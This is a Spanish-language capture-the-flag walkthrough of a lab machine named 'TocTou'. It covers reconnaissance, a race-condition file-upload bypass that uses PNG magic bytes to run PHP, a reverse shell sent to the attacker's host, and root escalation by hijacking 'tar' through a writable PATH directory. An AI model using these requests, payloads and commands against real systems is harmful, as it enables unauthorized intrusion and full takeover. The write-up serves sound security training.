# TocTou

Dificultad: Medio

***

### Reconocimiento

Se comprueba conectividad con la máquina objetivo:

```bash
ping -c 1 172.17.0.2
```

Responde correctamente, confirmando conectividad.

Se realiza un escaneo completo de puertos TCP:

```bash
sudo nmap -p- -sS --open --min-rate 1000 -n -vvv -Pn 172.17.0.2 -oG allPorts
```

Resultado relevante:

```
PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack ttl 64
```

Se enumera el servicio HTTP con scripts de Nmap:

```bash
sudo nmap -p80 --script http-enum,http-headers,http-methods,http-title,http-robots.txt -vvv 172.17.0.2 httpEnum
```

Información obtenida:

```
Server: Apache/2.4.69 (Debian)
http-title: Zumba Files — Envía archivos en segundos
Supported Methods: POST OPTIONS HEAD GET
/uploads/: Potentially interesting directory w/ listing on 'apache/2.4.69 (debian)'
```

También se identifica la tecnología web:

```bash
whatweb http://172.17.0.2
```

Resultado:

```
http://172.17.0.2 [200 OK] Apache[2.4.69], Country[RESERVED][ZZ], HTML5, HTTPServer[Debian Linux][Apache/2.4.69 (Debian)], IP[172.17.0.2], Script, Title[Zumba Files — Envía archivos en segundos]
```

Se realiza fuzzing de directorios y archivos:

```bash
ffuf -c -u http://172.17.0.2/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -fs 3070
```

Directorios encontrados:

```
uploads                 [Status: 301]
assets                  [Status: 301]
archivos                [Status: 301]
server-status           [Status: 403]
```

También se prueban extensiones:

```bash
ffuf -c -u http://172.17.0.2/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -e .php,.sql,.bak -fs 3070
```

El directorio `/uploads/` permite listado, lo cual es relevante para la explotación.

Al revisar el código fuente de la página se observa que se realiza una petición `POST` a `upload.php`. La aplicación permite subir archivos, en principio fotos, pero se plantea si es posible inyectar contenido PHP.

### Explotación

La aplicación dispone de un formulario que envía archivos mediante `POST /upload.php`. En principio solo permite subir fotos, pero se comprueba que se puede modificar una petición legítima capturada con Burp Suite.

La técnica consiste en enviar un archivo con:

* Extensión `.php`.
* Cabecera o magic bytes de PNG al inicio.
* `Content-Type: image/png`.
* Código PHP después de los bytes iniciales del PNG.

Petición modificada:

```http
POST /upload.php HTTP/1.1
Host: 172.17.0.2
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:160.0) Gecko/20100101 Firefox/160.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundaryfb170304b056ad898c9c88b131ad3897
Content-Length: 249
Origin: http://172.17.0.2
Sec-GPC: 1
Connection: keep-alive
Referer: http://172.17.0.2/
DNT: 1

------geckoformboundaryfb170304b056ad898c9c88b131ad3897
Content-Disposition: form-data; name="file"; filename="test.php"
Content-Type: image/png

PNG
<?php
echo "TOCTOU_TEST";
?>
------geckoformboundaryfb170304b056ad898c9c88b131ad3897--
```

La aplicación responde con un error indicando que ha detectado contenido potencialmente peligroso:

```http
HTTP/1.1 422 Unprocessable Entity
Date: Tue, 01 Dec 2026 17:08:09 GMT
Server: Apache/2.4.69 (Debian)
Content-Length: 107
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: application/json; charset=utf-8

{"ok":false,"error":"El an\u00e1lisis detect\u00f3 contenido potencialmente peligroso. Archivo rechazado."}
```

Sin embargo, si se refresca el listado de `/uploads/`, el archivo aparece subido:

```
Index of /uploads
[ICO]	Name	Last modified	Size	Description
[PARENTDIR]	Parent Directory	 	- 	 
[ ]	test.php	2026-12-01 17:08 	38 	 
Apache/2.4.69 (Debian) Server at 172.17.0.2 Port 80
```

Al acceder a `/uploads/test.php`, el código PHP se ejecuta:

```
�PNG
TOCTOU_TEST
```

Esto confirma una condición de carrera tipo TOCTOU: el archivo se escribe en `/uploads/` antes de que termine la validación. Aunque la aplicación detecte contenido peligroso y elimine el archivo después, existe una ventana de tiempo en la que el archivo ya está accesible y Apache lo ejecuta. Por tanto, el problema no es solo la subida de archivos, sino el orden de operaciones entre la escritura, la validación y el borrado.

Aprovechando esta ventana se sube una reverse shell PHP. Se configura el payload con la IP de la máquina atacante y el puerto de escucha:

```php
$ip = '172.17.0.1';
$port = 4444;
```

Se prepara el listener:

```bash
nc -lvnp 4444
```

Se sube la reverse shell como archivo `.php` con cabecera PNG y se accede a él desde `/uploads/` durante la ventana de tiempo en la que el archivo sigue disponible. La conexión se recibe correctamente:

```
Listening on 0.0.0.0 4444
Connection received on 172.17.0.2 56774
Linux 88953982e1b0 7.3.5-zen1-1-zen #1 ZEN SMP PREEMPT_DYNAMIC Tue, 17 Nov 2026 22:28:55 +0000 x86_64 GNU/Linux
 17:14:11 up  7:32,  0 users,  load average: 2.10, 2.56, 1.90
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU  WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
bash: cannot set terminal process group (23): Inappropriate ioctl for device
bash: no job control in this shell
www-data@88953982e1b0:/$
```

Se obtiene acceso a la máquina como el usuario `www-data`.

### Escalada de privilegios

Una vez dentro como `www-data`, se comprueba que `python3` y `python` no están instalados. Se intenta estabilizar la shell con `script`:

```bash
script -qc /bin/bash /dev/null
```

Se ajustan variables de entorno:

```bash
export SHELL=bash
export TERM=xterm-256color
stty rows 47 columns 194
```

Se enumeran usuarios y privilegios:

```bash
id
groups
whoami
sudo -l
```

`sudo` no está disponible. Se buscan binarios SUID y SGID:

```bash
getcap -r / 2>/dev/null
find / -type f -perm -4000 2>/dev/null
find / -type f -perm -2000 2>/dev/null
```

Resultados SUID:

```
/usr/bin/mount
/usr/bin/chsh
/usr/bin/su
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/umount
```

Resultados SGID:

```
/usr/sbin/unix_chkpwd
/usr/bin/expiry
/usr/bin/chage
/usr/bin/crontab
```

No hay `docker`. Se revisan procesos:

```bash
ps aux
```

Se observa que el contenedor ejecuta Apache y cron como root:

```
root           1  0.0  0.0   2680  1788 ?        Ss   16:54   0:00 /bin/sh -c service apache2 start && service cron start && tail -f /dev/null
root          23  0.0  0.0 238036 23424 ?        Ss   16:54   0:00 /usr/sbin/apache2 -k start
root          42  0.0  0.0   3864  1884 ?        Ss   16:54   0:00 /usr/sbin/cron
root          43  0.0  0.0   2624  1604 ?        S    16:54   0:00 tail -f /dev/null
```

Se revisa el sistema de archivos y se encuentra `/opt/zumba`:

```bash
ls -l /opt/
ls -l /opt/zumba/
```

Resultado:

```
total 8
drwxr-xr-x 1 root root 4096 Oct 27 22:02 zumba
```

```
total 8
-rwxr-xr-x 1 root     root      755 Oct 27 22:00 backup.sh
drwxrwxr-x 1 www-data www-data 4096 Oct 27 22:02 bin
```

El directorio `/opt/zumba/bin` es propiedad de `www-data` y tiene permisos de escritura. Se lee el script `backup.sh`:

```bash
cat /opt/zumba/backup.sh
```

Contenido:

```bash
#!/bin/bash
#
# Zumba Files — copia de seguridad periódica de la carpeta de subidas.
# Pensado para ejecutarse desde cron. Comprime /var/www/html/uploads en
# /var/backups para poder recuperar envíos recientes si algo va mal.
#
# NOTA del equipo: cargamos nuestro directorio de utilidades propio delante
# del PATH para poder usar versiones "tuneadas" de las herramientas de backup.
export PATH=/opt/zumba/bin:$PATH

STAMP=$(date +%Y%m%d-%H%M%S)
cd /var/www/html/uploads || exit 0

# Empaquetamos el contenido actual de la carpeta de subidas.
tar -czf "/var/backups/uploads-${STAMP}.tar.gz" . 2>/dev/null

# Rotación simple: conservamos solo las 5 copias más recientes.
ls -1t /var/backups/uploads-*.tar.gz 2>/dev/null | tail -n +6 | xargs -r rm -f
```

El script antepone `/opt/zumba/bin` al `PATH` antes de llamar a `tar`. Como el directorio es escribible por `www-data`, se puede secuestrar el binario `tar` para que se ejecute código como root cuando cron lance `backup.sh`.

Se comprueba que el directorio está vacío:

```bash
ls -la /opt/zumba/bin/
```

Resultado:

```
total 12
drwxrwxr-x 1 www-data www-data 4096 Oct 27 22:02 .
drwxr-xr-x 1 root     root    4096 Oct 27 22:00 ..
```

Se crea un script malicioso llamado `tar` en `/opt/zumba/bin`:

```bash
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash && chmod 4777 /tmp/rootbash\n' > /opt/zumba/bin/tar
chmod +x /opt/zumba/bin/tar
```

Se verifica el contenido:

```bash
cat /opt/zumba/bin/tar
```

Resultado:

```
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 4777 /tmp/rootbash
```

Se espera a que cron ejecute `backup.sh` como root. Cuando se ejecuta, el script malicioso `tar` copia `/bin/bash` a `/tmp/rootbash` y le asigna el bit SUID. Se comprueba:

```bash
ls -l /tmp/
```

Resultado:

```
-rwsrwxrwx 1 root root 1298416 Dec  1 18:02 rootbash
```

Se ejecuta el binario SUID con la opción `-p` para mantener privilegios:

```bash
/tmp/rootbash -p
```

Se obtiene una shell como root:

```
rootbash-5.2# whoami
root
rootbash-5.2#
```

Con esto se completa la escalada de privilegios a `root`.
